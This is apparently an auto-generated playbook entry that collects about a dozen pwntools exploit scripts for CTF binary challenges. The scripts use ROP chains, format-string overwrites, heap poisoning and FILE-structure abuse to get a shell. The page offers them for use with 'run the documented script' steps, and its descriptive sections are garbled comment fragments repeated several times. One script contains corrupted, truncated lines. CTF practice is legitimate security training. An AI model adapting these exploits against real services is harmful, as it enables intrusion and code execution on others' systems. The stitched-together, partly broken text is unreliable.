# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-80D5FF8144A4D843`
> Repository: nobodyisnobody/write-ups
> Original path: 404CTF.2023/pwn/La.feuille.blanche/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/404CTF.2023/pwn/La.feuille.blanche/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** 404 CTF.2023
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- change -l0 to -l1 for more gadgets onegadgets = one_gadget(libc.path, libc.address) shortcuts # return data between d1 and d2

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- change -l0 to -l1 for more gadgets onegadgets = one_gadget(libc.path, libc.address) shortcuts # return data between d1 and d2

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python
- Git

## Tools

python, pwntools, gdb, git, socat

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- change -l0 to -l1 for more gadgets onegadgets = one_gadget(libc.path, libc.address) shortcuts # return data between d1 and d2

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("la_feuille_blanche_patched")
libc = ELF("./libc6-i386_2.27-3ubuntu1.6_amd64.so")
ld = ELF("./ld-2.27.so")

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l0', filename]).decode().split(' ')]
#onegadgets = one_gadget(libc.path, libc.address)

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "challenges.404ctf.fr", "31822"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

buff = exe.bss(0x800)
leave_ret = 0x0804844e # pop ebp ; cld ; leave ; ret
gadget0 = 0x08048405 # add eax, 0x804a01c ; add ecx, ecx ; ret
pop3 = 0x080484e9 # : pop esi ; pop edi ; pop ebp ; ret
pop7 = 0x080484e5 # add esp, 0xc ; pop ebx ; pop esi ; pop edi ; pop ebp ; ret
'''
read + 0x72
0xf7df4792 :	mov    eax,DWORD PTR [esp+0x8]
   0xf7df4796 :	add    esp,0x14
   0xf7df4799 :	pop    ebx
   0xf7df479a :	pop    esi
   0xf7df479b :	ret    
'''

gadget_add = 0x080484dd # add dword ptr [ebx - 0x1c6ef3c], eax ; jne 0x80484c8 ; add esp, 0xc ; pop ebx ; pop esi ; pop edi ; pop ebp ; ret
pop_ebx = 0x080482c9 # pop ebx ; ret
pop_edi_ebp = 0x080484ea # pop edi ; pop ebp ; ret

payload = b'A'*0x1c+p32(buff-4)
payload += p32(exe.sym['read'])+p32(pop3)+p32(0)+p32(buff)+p32(0x200)+p32(leave_ret)+p32(buff)

p.send(payload.ljust(0x50,b'\x00'))

payload2 = p32(pop7)+p32(pop_ebx)+p32(exe.got['read']+0x1c6ef3c)+p32(pop_edi_ebp)+p32(0x3f8e4672)+p32(0xdeadbeef)+p32(gadget_add)+p32(0xdeadbeef)*2

payload2 += p32(exe.sym['read'])+p32(0xdeadbeef)*2+p32(  0x100000000-((libc.sym['read']+0x72)-libc.sym['system']) ) +p32(0xdeadbeef)*2+p32(exe.got['read']+0x1c6ef3c)+p32(0xdeadbeef)
payload2 += p32(pop_edi_ebp)+p32(0x3f8e4672)+p32(0xdeadbeef)+p32(gadget_add)+p32(0xdeadbeef)*2
payload2 += p32(exe.sym['read'])+p32(pop_ebx)+p32(buff+104)+b'/bin/sh\x00'

print('size payload2 = '+str(len(payload2)))
p.send(payload2.ljust(0x72,b'\x00'))

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- change -l0 to -l1 for more gadgets shortcuts # return data between d1 and d2

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l0', filename]).decode().split(' ')]

# shortcuts
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./chall_patched')
libc = ELF('./libc.so.6')
rop = ROP(exe)

host, port = "{target_ip}", "13370"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

onegadgets = one_gadget('libc.so.6')
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret = rop.find_gadget(['ret'])[0]
add_gadget = 0x00000000004011fc # add dword ptr [rbp - 0x3d], ebx ; nop ; ret
pop_gadget = 0x000000000040142a # pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret

sla('size: ', '0')
payload = b'A'*0x40+p64(0x404a00)+p64(pop_gadget)+p64( onegadgets[1] - libc.sym['printf'])+p64(exe.got['printf']+0x3d)+p64(0)*4+p64(add_gadget)+p64(exe.sym['printf'])
sla('data: ', payload)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *
import os

context.update(arch="amd64",os="linux")
context.log_level = 'info'

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('n0tes-revenge')
libc = ELF('libc.so.6')

if args.REMOTE:
  host, port = "n0tes-revenge.ctf.bsidestlv.com", "9999"
else:
  host, port = "127.0.0.1", "8080"

p = remote(host,port)

def add(data):
  sla('>> ', '1')
  sla('Content: ', data)

def edit(offset,data):
  sla('>> ', '2')
  sla('Offset: ', str(offset))
  sa('): ', data)

# edit and return leak
def editl(offset,data):
  sla('>> ', '2')
  sla('Offset: ', str(offset))
  p.recvuntil('----\n', drop=True)
  buff = p.recv(16)
  sa('): ', data)
  return buff

sla('>> ', '4')
exe.address = int(rcu('@',']'),16)-0x11f9
logleak('prog base', exe.address)

add('A')

libc.address = u64(editl(215576,b'\x0a')[0:8]) - libc.sym['malloc']
logbase()

# leak stack value
stack = u64(editl(0x34a48 ,b'\x0a')[0:8])
logleak('stack', stack)
# calculate chunks mapping address
chunks = u64(editl(0x339f0 ,b'\x0a')[0:8]) - 0x2bd5e
logleak('chunks', chunks)

# copy payload to edit function stack return address (in two round
rop = ROP(libc)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret = rop.find_gadget(['ret'])[0]
payload = p64(ret)+p64(libc.sym['system'])
edit((stack-0x118)-chunks, payload)
# ok we got shell after edit
payload = p64(pop_rdi)+p64(next(libc.search(b'/bin/sh')))
edit((stack-0x128)-chunks, payload)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("fortune_patched")
libc = ELF('./libc.so.6')

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l1', filename]).decode().split(' ')]
#onegadgets = one_gadget(libc.path, libc.address)

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = 'blackhat.flagyard.com','30056'

if args.REMOTE:
  p = remote(host,port)
else:
  if args.GDB:
    p = gdb.debug([exe.path], gdbscript = '''
    source ~/gdb.plugins/gef.bata24.git/gef.py
    gef config context.show_opcodes_size 9
    si
#    brva 0x136c
#    brva 0x1318
#    brva 0x132b
#    brva 0x136c
    brva 0x13ba
    b __run_exit_handlers
    c
     ''')
  else:
    p = process([exe.path])

def get(idx):
  sla('> ','1')
  sla(': ', str(idx))

def set(msg):
  sla('> ','2')
  sa(': ', msg)

# first leak .bss address
get(-19)
leak = u64(rcu('\n', '\n').ljust(8,b'\x00'))
exe.address = leak-0x4008
# calculate program base mapping address
logleak('prog base = ', exe.address)
# put exe.got address on .bss
set(p64(exe.got['printf'])+b'\n')
# print it
get(-16)
# calculate libc base address from printf address leak
libc.address = u64(rcu('\n', '\n').ljust(8,b'\x00'))-libc.sym['printf']
# print libc base address
logbase()
 
onegadgets = one_gadget(libc.path, libc.address)
target = onegadgets[8]

# overwrite link_map address on stack to shift l_addr
set('%'*0x10+'%'+(str((exe.address & 0xffff)+(0x4020-0x3d88)))+'c%32$hn'+'\n')
set(p64(exe.address+0x4030)+b'\n')
get(-16)

# write onegadget address on .bss, it will be executed at exit, via __run_exit_handlers
# as explained here:  https://github.com/nobodyisnobody/docs/tree/main/code.execution.on.last.libc/#2---targetting-ldso-link_map-structure
#
set(p64(target)+b'\n')
# now we exit
sla('> ', '3')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- change -l0 to -l1 for more gadgets onegadgets = one_gadget('libc.so.6', libc.address)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l1', filename]).decode().split(' ')]
#onegadgets = one_gadget('libc.so.6', libc.address)

exe = ELF('./microroptor_patched')
libc = ELF('./libc.so.6')

host, port = "challenges.france-cybersecurity-challenge.fr", "2052"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

base = int(p.recvuntil('\n',drop=True),16) - 0x4010

gadget1 = base + 0x000000000000116f # pop rdi ; ret
gadget2 = base + 0x0000000000001171 # pop rdx ; ret
gadget3 = base + 0x0000000000001249 # pop rsi ; pop r15 ; ret
gadget4 = base + 0x000000000000114f # pop rbp ; ret
gadget5 = base + 0x00000000000011ec # leave ; ret
gadget6 = base + 0x0000000000001173 # syscall
bss = base + 0x49f8

payload = 'A'*0x28+p64(gadget1)+p64(base+exe.got['printf'])+p64(base+exe.sym['puts'])
payload += p64(gadget1)+p64(0)+p64(gadget3)+p64(bss)+p64(0)+p64(gadget2)+p64(59)+p64(base+exe.sym['read'])
payload += p64(gadget1)+p64(bss)+p64(gadget3)+p64(0)*2+p64(gadget2)+p64(0)+p64(gadget6)
payload = payload.ljust(0x200,'\x00')

p.send(payload)
p.recvuntil('master.\n', drop=True)
libc.address = u64(p.recvuntil('\n',drop=True).ljust(8,'\x00')) - libc.sym['printf']
print('libc base = '+hex(libc.address))

bss = base + 0x49f0

payload2 = b'/bin/sh'.ljust(59,'\x00')
p.send(payload2)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.terminal = ['xfce4-terminal', '--title=GDB-Pwn', '--zoom=0', '--geometry=128x98+1100+0', '-e']
context.log_level = 'info'

exe = ELF("chal_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-2.35.so")

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l1', filename]).decode().split(' ')]

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

# for local tests:
# ulimit -n 2048
# socat TCP-LISTEN:1337,nodelay,reuseaddr,fork EXEC:'./chal_patched'
host, port = "127.0.0.1", "1337"

if args.REMOTE:
  host, port = "wfw3.2023.ctfcompetition.com", "1337"

p = remote(host,port)

if args.GDB:
  q = process("xfce4-terminal --title=GDB-Pwn --zoom=0 --geometry=128x98+1100+0 -x gdb -ex 'source ~/gdb.plugins/gef.bata24.git/gef.py' -ex 'brva 0x1423' -ex 'c' -p `pidof chal_patched`", shell=True)
  sleep(1)

while (True):
  line = p.recvline()
  if b'libc.so.6' in line:
   libc.address = int(line[0:12],16)
   logbase()
   break
  if b'syscall' in line:
    break

rop = ROP(libc)
onegadgets = one_gadget(libc.path, libc.address)

pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
gadget1 = libc.address+0x00000000001269f7 # and rsp, 0xfffffffffffffff0 ; mov rdi, r8 ; call rdx
pop_rdx_r12 = libc.address+0x000000000011f497 # pop rdx ; pop r12 ; ret

# overwrite sub rsp, 0x68 in open64 function, 	and replace it by sub rsp, 0x43
# next open64 will return to our rop
payload = hex(libc.address+0x1146a3)+' 1'
sa('\n\n', payload.ljust(64,'\x00'))

# payload to align the stack , and jump to a one gadget
payload = b'0x0 1'+p64(libc.address+0x21b100)*3
payload += p64(pop_rdx_r12)+p64(onegadgets[8])+p64(0xdeadbeef)+p64(gadget1)
p.send(payload)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("rickroll_patched")
libc = ELF("./libc-2.31.so")

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l0', filename]).decode().split(' ')]
#onegadgets = one_gadget(libc.path, libc.address)

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "lac.tf", "31135"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

payload = '%39$p%4463c%8$hn'+p64(exe.got['puts'])
sla("Lyrics: ", payload)

libc.address = int(rcu('and ',' '),16)-0x23d0a
onegadgets = one_gadget(libc.path, libc.address)
logbase()

sla('Lyrics: ', fmtstr_payload(7, {exe.got['setbuf']: onegadgets[2]})+"PIPO")

p.sendline('id;cat flag*')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("rut_roh_relro_patched")
libc = ELF("./libc-2.31.so")

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l1', filename]).decode().split(' ')]

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "lac.tf", "31134"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

# leak libc, stack & prog base
sla('post?\n', '%3$p.%68$p.%70$p.')
libc.address = int(rcu('post:\n','.'),16)-0xec833
logbase()
stack = int(p.recvuntil('.',drop=True),16)
logleak('stack',stack)
exe.address = int(p.recvuntil('.',drop=True),16)-0x1220
logleak('prog base', exe.address)

rop = ROP(libc)
onegadgets = one_gadget(libc.path, libc.address)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]

# write ROP on stack return address
payload = p64(pop_rdi)+p64(next(libc.search('/bin/sh')))+p64(libc.sym['system'])
sla('post?\n', fmtstr_payload(6, {(stack-0xe8): payload}))

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("stuff_patched")
libc = ELF("./libc.so.6")

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l1', filename]).decode().split(' ')]
#onegadgets = one_gadget(libc.path, libc.address)

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "lac.tf", "31182"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

leave_ret = 0x401234
ret = 0x000000000040101a #  ret

sla('stuff\n', '1')
heap = int(rcu(': ', '\n'),16)
logleak('heap', heap)

# pivot on heap, and read other payload
payload = '2'.rjust(8,b' ')+p64(heap)+p64(0x40120f)+p64(heap-0x1008)+p64(leave_ret)
sa('stuff\n', payload)

# second payload put libc address in rsi, and leak it
p.send(p64(heap-0x1008)*2+p64(0x40102c)+p64(0x4011f6))

# get our leak & calculate libc base
leak2 = int(rcu(': ', '\n'),16)
print('leak2 = '+hex(leak2))
libc.address = leak2 - 0x1d5a40
logbase()

onegadgets = one_gadget(libc.path, libc.address)
pop_rbx = libc.address + 0x0000000000031f61 # pop rbx ; ret

# clean rbx for filling gadgets constraints, then call onegadget
payload = '2'.rjust(8,b' ')+p64(0)*2+p64(pop_rbx)+p64(0)+p64(onegadgets[0])
sla('stuff\n', payload)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'error'

exe = ELF("chall_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")
context.log_level = 'info'

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l1', filename]).decode().split(' ')]

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "{target_ip}", "1337"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

# overwrite LSB of libc_main return address, to return to main & leak libc address at the same time
payload = 'A'*0x18+p8(0x76)
sa('movie?: \n', payload)

# get our libc leak
libc.address = u64(rcu('A'*0x18, b'\x3f').ljust(8,b'\x00')) - 0x29d76
logbase()
onegadgets = one_gadget(libc.path, libc.address)

# __free_hook is just used to have a writable address in rbp
payload = 'A'*0x10+p64(libc.sym['__free_hook'])+p64(onegadgets[0])
sa('movie?: \n', payload)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- change -l0 to -l1 for more gadgets shortcuts

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("./chall_patched")
libc = ELF("./libc-2.31.so")

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l0', filename]).decode().split(' ')]

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sla(delim,line): return p.sendlineafter(delim,line)

rop = ROP(exe)

host, port = "babyfile.seccon.games", "3157"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

def write(offset, data):
  sla('> ','2')
  sla('offset: ', str(offset))
  sla('value: ', str(data))

def write8(offset,data):
  for i in range(8):
    val = (data>>(i ','1')

# fflush to populate buffer pointer
write(0xd8,0xa0)
write(1,0x18)
sla('> ','1')

# fflush second time leaking libc address
write(32,0)
write(40,0xf0)
sla('> ','1')
# calculate libc base
leak = p.recv(0xf0)
libc.address = u64(leak[0x70:0x78]) - 0x1e8f60
logbase()

if args.REMOTE:
  random = libc.address + 0x1f3570
else:
  random = libc.address + 0x1f35f0
logleak('random', random)

write8(0x20, random)
write8(0x28, random+8)
sla('> ', '1')
randval = u64(p.recv(8))
logleak('random value: ', randval)

# jump to cookie_write
io_cookie_write = libc.address + 0x1e8a98
onegadgets = one_gadget(libc.path, libc.address)

rol = lambda val, r_bits, max_bits, rv: \
    ((val^rv) > (max_bits-(r_bits%max_bits)))

# encode onegadget address and jump to it, and get shell
write8(0xf0, rol(onegadgets[1], 0x11, 64, randval))
write8(0x98, io_cookie_write-0x60)
sla('> ','1')
# enjoy shell
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("task_patched")
libc = ELF("./libc-2.27.so")
ld = ELF("./ld-2.27.so")

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l1', filename]).decode().split(' ')]

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "0.cloud.chals.io", "29394"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

def add(size):
  sla('>> ', '1')
  sla('size:\n', str(size))

def edit(idx,data):
  sla('>> ', '2')
  sla('index:\n', str(idx))
  sa('content:\n', data)

def free(idx):
  sla('>> ', '3')
  sla('index:\n', str(idx))

def show(idx):
  sla('>> ', '4')
  sla('index:\n', str(idx))

add(0x800)
add(0x18)
add(0x18)
free(0)
show(0)
libc.address = u64(rcu('OUTPUT: ', '\n').ljust(8,b'\x00'))-0x3ebca0
logbase()
onegadgets = one_gadget(libc.path, libc.address)

free(1)
free(2)
show(2)
heap = u64(rcu('OUTPUT: ', '\n').ljust(8,b'\x00'))-0xa70
logleak('heap base', heap)

edit(2,p64(exe.sym['magic_library']))
add(0x18)
add(0x18)

edit(4, p64(onegadgets[0]))

sla('>> ', '17')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("printfail_patched")
libc = ELF("./libc-2.31.so")

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l0', filename]).decode().split(' ')]

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

host, port = "puffer.utctf.live", "4630"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

# leak values from stacks, stack,exe,libc
payload1 = '%8$p.%4$p.%13$p.%7$hhn'
sla('overs.\n', payload1)
stack = int(rcu("0x" , "."),16)
logleak('stack', stack)
exe.address = int(rcu("0x" , "."),16)-0x4040
logleak('prog base', exe.address)
libc.address = int(rcu("0x" , "."),16)-0x24083
logbase()

onegadgets = one_gadget(libc.path, libc.address)
myrop = p64(onegadgets[1])

# write rop to libc main return address on stack
for i in range(len(myrop)>>1):
  print('writing word: '+str(i))
  # first write address to pos 43 (argv[0]) on stack
  target = (stack-5)+(i*2)
  payload2 = '%c'*13+'%'+str(target & 0xffff)+'c%hn%7$hhnPIPO'
  sla('chance.\n', payload2)
  p.recvuntil('PIPO',drop=True)

  # then write value to address in pos 43
  value = u16(myrop[i*2:(i*2)+2])
  if (value):
    payload3 = '%'+str(value)+'c%43$hn%7$nPOPI'
  else:
    payload3 = '%43$hn%c%7$hnPOPI'
  sla('chance.\n', payload3)
  p.recvuntil('POPI',drop=True)

p.sendline('p')
# now we got shell

sl('id;cat flag*')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `404CTF.2023/pwn/La.feuille.blanche/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/404CTF.2023/pwn/La.feuille.blanche/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/ASIS.CTF.Quals.2022/pwn/Baby.scan.I/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/BSidesTLV.2023.CTF/pwn/n0tes.revenge/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Blackhat.MEA.CTF.Finals.2023/pwn/fortune/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/FCSC.2022/pwn/microroptor/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Google.CTF.Quals.2023/pwn/write-flag-where.series/write-flag-where3/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/LA.CTF.2023/pwn/rickroll/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/LA.CTF.2023/pwn/rut-roh-relro/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/LA.CTF.2023/pwn/stuff/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/NiteCTF.2022/pwn/Toosmall/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/SECCON.CTF.2022.Quals/pwn/babyfile/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/TyphoonCon.CTF.2023/pwn/BookManager/working.exploit.py
